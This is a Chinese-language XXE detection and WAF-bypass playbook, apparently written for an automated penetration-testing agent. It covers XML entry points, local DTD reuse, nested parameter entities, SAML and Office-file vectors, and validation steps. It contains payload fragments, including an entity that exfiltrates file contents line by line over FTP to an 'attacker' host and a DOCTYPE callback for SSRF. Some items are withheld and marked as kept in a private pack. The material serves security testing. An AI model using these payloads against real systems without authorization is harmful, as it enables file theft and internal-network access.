---
tech_stack:
- web
- waf
- xml
cwe_ids: []
chains_with:
- xxe
severity_boost: {}
whenToUse: XXE payload 被 WAF 拦截
preconditions:
- 已确认 XML 解析入口
- payload 被拦截
procedure:
- DTD 编码/外部引用变形
- 参数实体拆分
- 盲打带外替代
stopConditions:
- 所有变形均被拦截
---

# XXE 识别与 WAF 绕过手册
> **ID**: M10  <!-- 总索引 references/INDEX.md -->

> 用于 `injection-agent`（XML 外部实体假设形成前）。
> 素材蒸馏自 aimy hack-skills `xxe-xml-external-entity`（326 行 + SCENARIOS 112 行）+ 公开资源（XXE 利用进阶、Pass-the-Salt PHP filter 研究）。
> 与 `knowledge/06-xxe.md`（POC 目录）配套。

## 0. 证据门槛（先读）

- **实体不展开 ≠ 无漏洞**：盲 XXE 用 OAST 确认。
- 文件读取为只读；`expect://` RCE、Gopher 打内网需 RCE 批准。
- 每次一个变量：改 Content-Type、改 body 结构，分开记录。

## 1. 识别信号

- XML 输入点：SOAP、接受 `application/xml` 的 REST、SVG 上传、RSS/Atom 解析器。
- **非显然 XML**：JSON POST 改 `Content-Type: application/xml` 并重写 body（双格式解析器自动检测）。
- Office 文件上传（.docx/.xlsx/.pptx 是 ZIP 内 XML，导入/预览时解析）。
- PDF 生成器嵌入 URL/SVG（wkhtmltopdf/PrinceXML）。
- SAML 断言：base64 解码 `SAMLResponse`，注入 DOCTYPE 重编码提交。

## 2. 最刁钻过 WAF

1. **本地 DTD 注入**：外部 DTD 禁但本地 DTD 可读时覆盖内部实体：`/usr/share/yelp/dtd/docbookx.dtd`、`/usr/share/nmap/nmap.dtd`、`C:\Windows\System32\wbem\xml\cim20.dtd`。
2. **参数实体链嵌套**：payload 只引 `stage1.dtd`，文件读取在两次 DTD 获取后展开——浅层 WAF 查不到深层实体。
3. **FTP 逐行外带**：HTTP OOB 换行截断时，`<!ENTITY % send SYSTEM 'ftp://attacker:2121/%file;'>` 逐行发。
4. **错误触发外带（三层）**：引用不存在文件 `file:///nonexistent/%file;`、`jar:` 协议错误、整数溢出类型错误。
> 具体 payload / 绕过细节未随开源版提供（见私有知识包）。
7. **单引号绕 encoding 正则**（CVE-2024-45048）：`encoding='UTF-7'` 单引号 + UTF-7 实体。
8. **JAR 内部 DTD（Java）**：`jar:file:///usr/share/java/tomcat-*.jar!/javax/servlet/resources/web-app_2_3.dtd`。
> 具体 payload / 绕过细节未随开源版提供（见私有知识包）。
10. **DOCTYPE-only SSRF**：仅 `<!DOCTYPE foo PUBLIC "...ATTACKER...">` 触发 HTTP 回调确认。
> 具体 payload / 绕过细节未随开源版提供（见私有知识包）。
12. **容器上传向量**：DOCX 的 `[Content_Types].xml` 注入、SVG→PNG 转换管道（实体展开渲染进图片，OCR 读）。

## 3. 验证

1. 基础实体 `<!ENTITY xxe "test">` 引用看回显。
> 具体 payload / 绕过细节未随开源版提供（见私有知识包）。
3. 无回显 OAST：`<!ENTITY xxe SYSTEM "http://OAST/">`。
4. 攻击者 DTD OOB 文件外带。
5. 运行时用 上游平台 `probe oast` 确认盲 XXE。
